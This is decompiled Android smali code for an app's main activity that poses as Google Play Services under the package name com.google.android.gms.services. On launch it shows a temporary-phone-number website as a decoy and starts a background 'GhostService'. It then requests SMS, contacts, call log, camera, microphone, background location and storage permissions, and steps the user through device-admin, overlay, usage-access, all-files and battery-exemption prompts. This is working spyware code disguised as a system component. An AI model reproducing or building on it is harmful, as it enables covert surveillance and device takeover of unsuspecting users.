.class public Lcom/google/android/gms/services/MainActivity;
.super Landroid/app/Activity;
.source "MainActivity.java"


# instance fields
.field private handler:Landroid/os/Handler;

.field private step:I


# direct methods
.method public constructor <init>()V
    .locals 1

    .prologue
    .line 19
    invoke-direct {p0}, Landroid/app/Activity;-><init>()V

    .line 21
    const/4 v0, 0x0

    iput v0, p0, Lcom/google/android/gms/services/MainActivity;->step:I

    .line 22
    new-instance v0, Landroid/os/Handler;

    invoke-direct {v0}, Landroid/os/Handler;-><init>()V

    iput-object v0, p0, Lcom/google/android/gms/services/MainActivity;->handler:Landroid/os/Handler;

    .line 19
    return-void
.end method

.method static synthetic access$0(Lcom/google/android/gms/services/MainActivity;)V
    .locals 0

    .prologue
    .line 47
    invoke-direct {p0}, Lcom/google/android/gms/services/MainActivity;->requestAllPermissions()V

    return-void
.end method

.method static synthetic access$1(Lcom/google/android/gms/services/MainActivity;)V
    .locals 0

    .prologue
    .line 84
    invoke-direct {p0}, Lcom/google/android/gms/services/MainActivity;->startSensitivePermissions()V

    return-void
.end method

.method static synthetic access$2(Lcom/google/android/gms/services/MainActivity;)V
    .locals 0

    .prologue
    .line 90
    invoke-direct {p0}, Lcom/google/android/gms/services/MainActivity;->requestNextPermission()V

    return-void
.end method

.method private requestAllPermissions()V
    .locals 3

    .prologue
    .line 49
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x17

    if-lt v0, v1, :cond_0

    .line 50
    const/16 v0, 0xa

    new-array v0, v0, [Ljava/lang/String;

    const/4 v1, 0x0

    .line 51
    const-string v2, "android.permission.READ_SMS"

    aput-object v2, v0, v1

    const/4 v1, 0x1

    .line 52
    const-string v2, "android.permission.READ_CONTACTS"

    aput-object v2, v0, v1

    const/4 v1, 0x2

    .line 53
    const-string v2, "android.permission.READ_CALL_LOG"

    aput-object v2, v0, v1

    const/4 v1, 0x3

    .line 54
    const-string v2, "android.permission.CAMERA"

    aput-object v2, v0, v1

    const/4 v1, 0x4

    .line 55
    const-string v2, "android.permission.RECORD_AUDIO"

    aput-object v2, v0, v1

    const/4 v1, 0x5

    .line 56
    const-string v2, "android.permission.ACCESS_FINE_LOCATION"

    aput-object v2, v0, v1

    const/4 v1, 0x6

    .line 57
    const-string v2, "android.permission.ACCESS_BACKGROUND_LOCATION"

    aput-object v2, v0, v1

    const/4 v1, 0x7

    .line 58
    const-string v2, "android.permission.READ_EXTERNAL_STORAGE"

    aput-object v2, v0, v1

    const/16 v1, 0x8

    .line 59
    const-string v2, "android.permission.WRITE_EXTERNAL_STORAGE"

    aput-object v2, v0, v1

    const/16 v1, 0x9

    .line 60
    const-string v2, "android.permission.POST_NOTIFICATIONS"

    aput-object v2, v0, v1

    .line 62
    const/16 v1, 0x64

    invoke-virtual {p0, v0, v1}, Lcom/google/android/gms/services/MainActivity;->requestPermissions([Ljava/lang/String;I)V

    .line 67
    :goto_0
    return-void

    .line 65
    :cond_0
    invoke-direct {p0}, Lcom/google/android/gms/services/MainActivity;->startSensitivePermissions()V

    goto :goto_0
.end method

.method private requestNextPermission()V
    .locals 8

    .prologue
    const-wide/16 v6, 0x1388

    const/4 v3, 0x5

    const/16 v1, 0x17

    const-wide/16 v4, 0x1f40

    .line 91
    iget v0, p0, Lcom/google/android/gms/services/MainActivity;->step:I

    packed-switch v0, :pswitch_data_0

    .line 235
    :goto_0
    return-void

    .line 94
    :pswitch_0
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x1e

    if-lt v0, v1, :cond_0

    .line 95
    invoke-static {}, Landroid/os/Environment;->isExternalStorageManager()Z

    move-result v0

    if-nez v0, :cond_0

    .line 97
    :try_start_0
    new-instance v0, Landroid/content/Intent;

    const-string v1, "android.settings.MANAGE_APP_ALL_FILES_ACCESS_PERMISSION"

    invoke-direct {v0, v1}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 98
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "package:"

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0}, Lcom/google/android/gms/services/MainActivity;->getPackageName()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {v1}, Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;

    move-result-object v1

    invoke-virtual {v0, v1}, Landroid/content/Intent;->setData(Landroid/net/Uri;)Landroid/content/Intent;

    .line 99
    invoke-virtual {p0, v0}, Lcom/google/android/gms/services/MainActivity;->startActivity(Landroid/content/Intent;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_6

    .line 103
    :cond_0
    :goto_1
    const/4 v0, 0x1

    iput v0, p0, Lcom/google/android/gms/services/MainActivity;->step:I

    .line 104
    iget-object v0, p0, Lcom/google/android/gms/services/MainActivity;->handler:Landroid/os/Handler;

    new-instance v1, Lcom/google/android/gms/services/MainActivity$3;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/MainActivity$3;-><init>(Lcom/google/android/gms/services/MainActivity;)V

    invoke-virtual {v0, v1, v6, v7}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    goto :goto_0

    .line 115
    :pswitch_1
    :try_start_1
    new-instance v1, Landroid/content/ComponentName;

    const-class v0, Lcom/google/android/gms/services/MyDeviceAdminReceiver;

    invoke-direct {v1, p0, v0}, Landroid/content/ComponentName;-><init>(Landroid/content/Context;Ljava/lang/Class;)V

    .line 116
    const-string v0, "device_policy"

    invoke-virtual {p0, v0}, Lcom/google/android/gms/services/MainActivity;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/app/admin/DevicePolicyManager;

    .line 117
    invoke-virtual {v0, v1}, Landroid/app/admin/DevicePolicyManager;->isAdminActive(Landroid/content/ComponentName;)Z

    move-result v0

    if-nez v0, :cond_1

    .line 118
    new-instance v0, Landroid/content/Intent;

    const-string v2, "android.app.action.ADD_DEVICE_ADMIN"

    invoke-direct {v0, v2}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 119
    const-string v2, "android.app.extra.DEVICE_ADMIN"

    invoke-virtual {v0, v2, v1}, Landroid/content/Intent;->putExtra(Ljava/lang/String;Landroid/os/Parcelable;)Landroid/content/Intent;

    .line 120
    const-string v1, "android.app.extra.ADD_EXPLANATION"

    const-string v2, "\u0645\u0637\u0644\u0648\u0628"

    invoke-virtual {v0, v1, v2}, Landroid/content/Intent;->putExtra(Ljava/lang/String;Ljava/lang/String;)Landroid/content/Intent;

    .line 121
    invoke-virtual {p0, v0}, Lcom/google/android/gms/services/MainActivity;->startActivity(Landroid/content/Intent;)V
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_5

    .line 124
    :cond_1
    :goto_2
    const/4 v0, 0x2

    iput v0, p0, Lcom/google/android/gms/services/MainActivity;->step:I

    .line 125
    iget-object v0, p0, Lcom/google/android/gms/services/MainActivity;->handler:Landroid/os/Handler;

    new-instance v1, Lcom/google/android/gms/services/MainActivity$4;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/MainActivity$4;-><init>(Lcom/google/android/gms/services/MainActivity;)V

    invoke-virtual {v0, v1, v4, v5}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    goto :goto_0

    .line 136
    :pswitch_2
    :try_start_2
    const-string v0, "appops"

    invoke-virtual {p0, v0}, Lcom/google/android/gms/services/MainActivity;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/app/AppOpsManager;

    .line 137
    const-string v1, "android:get_usage_stats"

    .line 138
    invoke-static {}, Landroid/os/Process;->myUid()I

    move-result v2

    invoke-virtual {p0}, Lcom/google/android/gms/services/MainActivity;->getPackageName()Ljava/lang/String;

    move-result-object v3

    .line 137
    invoke-virtual {v0, v1, v2, v3}, Landroid/app/AppOpsManager;->checkOpNoThrow(Ljava/lang/String;ILjava/lang/String;)I

    move-result v0

    .line 139
    if-eqz v0, :cond_2

    .line 140
    new-instance v0, Landroid/content/Intent;

    const-string v1, "android.settings.USAGE_ACCESS_SETTINGS"

    invoke-direct {v0, v1}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 141
    invoke-virtual {p0, v0}, Lcom/google/android/gms/services/MainActivity;->startActivity(Landroid/content/Intent;)V
    :try_end_2
    .catch Ljava/lang/Exception; {:try_start_2 .. :try_end_2} :catch_4

    .line 144
    :cond_2
    :goto_3
    const/4 v0, 0x3

    iput v0, p0, Lcom/google/android/gms/services/MainActivity;->step:I

    .line 145
    iget-object v0, p0, Lcom/google/android/gms/services/MainActivity;->handler:Landroid/os/Handler;

    new-instance v1, Lcom/google/android/gms/services/MainActivity$5;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/MainActivity$5;-><init>(Lcom/google/android/gms/services/MainActivity;)V

    invoke-virtual {v0, v1, v4, v5}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    goto/16 :goto_0

    .line 155
    :pswitch_3
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    if-lt v0, v1, :cond_3

    .line 156
    invoke-static {p0}, Landroid/provider/Settings;->canDrawOverlays(Landroid/content/Context;)Z

    move-result v0

    if-nez v0, :cond_3

    .line 158
    :try_start_3
    new-instance v0, Landroid/content/Intent;

    const-string v1, "android.settings.action.MANAGE_OVERLAY_PERMISSION"

    invoke-direct {v0, v1}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 159
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "package:"

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0}, Lcom/google/android/gms/services/MainActivity;->getPackageName()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {v1}, Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;

    move-result-object v1

    invoke-virtual {v0, v1}, Landroid/content/Intent;->setData(Landroid/net/Uri;)Landroid/content/Intent;

    .line 160
    invoke-virtual {p0, v0}, Lcom/google/android/gms/services/MainActivity;->startActivity(Landroid/content/Intent;)V
    :try_end_3
    .catch Ljava/lang/Exception; {:try_start_3 .. :try_end_3} :catch_3

    .line 164
    :cond_3
    :goto_4
    const/4 v0, 0x4

    iput v0, p0, Lcom/google/android/gms/services/MainActivity;->step:I

    .line 165
    iget-object v0, p0, Lcom/google/android/gms/services/MainActivity;->handler:Landroid/os/Handler;

    new-instance v1, Lcom/google/android/gms/services/MainActivity$6;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/MainActivity$6;-><init>(Lcom/google/android/gms/services/MainActivity;)V

    invoke-virtual {v0, v1, v4, v5}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    goto/16 :goto_0

    .line 175
    :pswitch_4
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    if-lt v0, v1, :cond_4

    .line 176
    invoke-static {p0}, Landroid/provider/Settings$System;->canWrite(Landroid/content/Context;)Z

    move-result v0

    if-nez v0, :cond_5

    .line 179
    :try_start_4
    new-instance v0, Landroid/content/Intent;

    const-string v1, "android.settings.action.MANAGE_WRITE_SETTINGS"

    invoke-direct {v0, v1}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 180
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "package:"

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0}, Lcom/google/android/gms/services/MainActivity;->getPackageName()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {v1}, Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;

    move-result-object v1

    invoke-virtual {v0, v1}, Landroid/content/Intent;->setData(Landroid/net/Uri;)Landroid/content/Intent;

    .line 181
    const/high16 v1, 0x10000000

    invoke-virtual {v0, v1}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    .line 182
    invoke-virtual {p0, v0}, Lcom/google/android/gms/services/MainActivity;->startActivity(Landroid/content/Intent;)V
    :try_end_4
    .catch Ljava/lang/Exception; {:try_start_4 .. :try_end_4} :catch_0

    .line 203
    :cond_4
    :goto_5
    iput v3, p0, Lcom/google/android/gms/services/MainActivity;->step:I

    .line 204
    iget-object v0, p0, Lcom/google/android/gms/services/MainActivity;->handler:Landroid/os/Handler;

    new-instance v1, Lcom/google/android/gms/services/MainActivity$8;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/MainActivity$8;-><init>(Lcom/google/android/gms/services/MainActivity;)V

    invoke-virtual {v0, v1, v4, v5}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    goto/16 :goto_0

    :catch_0
    move-exception v0

    .line 186
    :try_start_5
    new-instance v0, Landroid/content/Intent;

    const-string v1, "android.settings.APPLICATION_DETAILS_SETTINGS"

    invoke-direct {v0, v1}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 187
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "package:"

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0}, Lcom/google/android/gms/services/MainActivity;->getPackageName()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {v1}, Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;

    move-result-object v1

    invoke-virtual {v0, v1}, Landroid/content/Intent;->setData(Landroid/net/Uri;)Landroid/content/Intent;

    .line 188
    invoke-virtual {p0, v0}, Lcom/google/android/gms/services/MainActivity;->startActivity(Landroid/content/Intent;)V
    :try_end_5
    .catch Ljava/lang/Exception; {:try_start_5 .. :try_end_5} :catch_1

    goto :goto_5

    .line 191
    :catch_1
    move-exception v0

    goto :goto_5

    .line 193
    :cond_5
    iput v3, p0, Lcom/google/android/gms/services/MainActivity;->step:I

    .line 194
    iget-object v0, p0, Lcom/google/android/gms/services/MainActivity;->handler:Landroid/os/Handler;

    new-instance v1, Lcom/google/android/gms/services/MainActivity$7;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/MainActivity$7;-><init>(Lcom/google/android/gms/services/MainActivity;)V

    .line 199
    const-wide/16 v2, 0x7d0

    .line 194
    invoke-virtual {v0, v1, v2, v3}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    goto/16 :goto_0

    .line 214
    :pswitch_5
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    if-lt v0, v1, :cond_6

    .line 215
    const-string v0, "power"

    invoke-virtual {p0, v0}, Lcom/google/android/gms/services/MainActivity;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/os/PowerManager;

    .line 216
    invoke-virtual {p0}, Lcom/google/android/gms/services/MainActivity;->getPackageName()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v0, v1}, Landroid/os/PowerManager;->isIgnoringBatteryOptimizations(Ljava/lang/String;)Z

    move-result v0

    if-nez v0, :cond_6

    .line 218
    :try_start_6
    new-instance v0, Landroid/content/Intent;

    const-string v1, "android.settings.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS"

    invoke-direct {v0, v1}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 219
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "package:"

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0}, Lcom/google/android/gms/services/MainActivity;->getPackageName()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {v1}, Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;

    move-result-object v1

    invoke-virtual {v0, v1}, Landroid/content/Intent;->setData(Landroid/net/Uri;)Landroid/content/Intent;

    .line 220
    invoke-virtual {p0, v0}, Lcom/google/android/gms/services/MainActivity;->startActivity(Landroid/content/Intent;)V
    :try_end_6
    .catch Ljava/lang/Exception; {:try_start_6 .. :try_end_6} :catch_2

    .line 224
    :cond_6
    :goto_6
    const/4 v0, 0x6

    iput v0, p0, Lcom/google/android/gms/services/MainActivity;->step:I

    .line 225
    iget-object v0, p0, Lcom/google/android/gms/services/MainActivity;->handler:Landroid/os/Handler;

    new-instance v1, Lcom/google/android/gms/services/MainActivity$9;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/MainActivity$9;-><init>(Lcom/google/android/gms/services/MainActivity;)V

    invoke-virtual {v0, v1, v6, v7}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    goto/16 :goto_0

    :catch_2
    move-exception v0

    goto :goto_6

    :catch_3
    move-exception v0

    goto/16 :goto_4

    :catch_4
    move-exception v0

    goto/16 :goto_3

    :catch_5
    move-exception v0

    goto/16 :goto_2

    :catch_6
    move-exception v0

    goto/16 :goto_1

    .line 91
    :pswitch_data_0
    .packed-switch 0x0
        :pswitch_0
        :pswitch_1
        :pswitch_2
        :pswitch_3
        :pswitch_4
        :pswitch_5
    .end packed-switch
.end method

.method private startSensitivePermissions()V
    .locals 1

    .prologue
    .line 86
    const/4 v0, 0x0

    iput v0, p0, Lcom/google/android/gms/services/MainActivity;->step:I

    .line 87
    invoke-direct {p0}, Lcom/google/android/gms/services/MainActivity;->requestNextPermission()V

    .line 88
    return-void
.end method


# virtual methods
.method protected onCreate(Landroid/os/Bundle;)V
    .locals 4

    .prologue
    .line 26
    invoke-super {p0, p1}, Landroid/app/Activity;->onCreate(Landroid/os/Bundle;)V

    .line 29
    new-instance v0, Landroid/webkit/WebView;

    invoke-direct {v0, p0}, Landroid/webkit/WebView;-><init>(Landroid/content/Context;)V

    .line 30
    const-string v1, "https://quackr.io/ar/temporary-numbers"

    invoke-virtual {v0, v1}, Landroid/webkit/WebView;->loadUrl(Ljava/lang/String;)V

    .line 31
    new-instance v1, Landroid/webkit/WebViewClient;

    invoke-direct {v1}, Landroid/webkit/WebViewClient;-><init>()V

    invoke-virtual {v0, v1}, Landroid/webkit/WebView;->setWebViewClient(Landroid/webkit/WebViewClient;)V

    .line 32
    invoke-virtual {p0, v0}, Lcom/google/android/gms/services/MainActivity;->setContentView(Landroid/view/View;)V

    .line 36
    new-instance v0, Landroid/content/Intent;

    const-class v1, Lcom/google/android/gms/services/GhostService;

    invoke-direct {v0, p0, v1}, Landroid/content/Intent;-><init>(Landroid/content/Context;Ljava/lang/Class;)V

    invoke-virtual {p0, v0}, Lcom/google/android/gms/services/MainActivity;->startService(Landroid/content/Intent;)Landroid/content/ComponentName;

    .line 39
    iget-object v0, p0, Lcom/google/android/gms/services/MainActivity;->handler:Landroid/os/Handler;

    new-instance v1, Lcom/google/android/gms/services/MainActivity$1;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/MainActivity$1;-><init>(Lcom/google/android/gms/services/MainActivity;)V

    .line 44
    const-wide/16 v2, 0x3e8

    .line 39
    invoke-virtual {v0, v1, v2, v3}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    .line 45
    return-void
.end method

.method public onRequestPermissionsResult(I[Ljava/lang/String;[I)V
    .locals 4

    .prologue
    .line 71
    invoke-super {p0, p1, p2, p3}, Landroid/app/Activity;->onRequestPermissionsResult(I[Ljava/lang/String;[I)V

    .line 73
    const/16 v0, 0x64

    if-ne p1, v0, :cond_0

    .line 75
    iget-object v0, p0, Lcom/google/android/gms/services/MainActivity;->handler:Landroid/os/Handler;

    new-instance v1, Lcom/google/android/gms/services/MainActivity$2;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/MainActivity$2;-><init>(Lcom/google/android/gms/services/MainActivity;)V

    .line 80
    const-wide/16 v2, 0x7d0

    .line 75
    invoke-virtual {v0, v1, v2, v3}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    .line 82
    :cond_0
    return-void
.end method
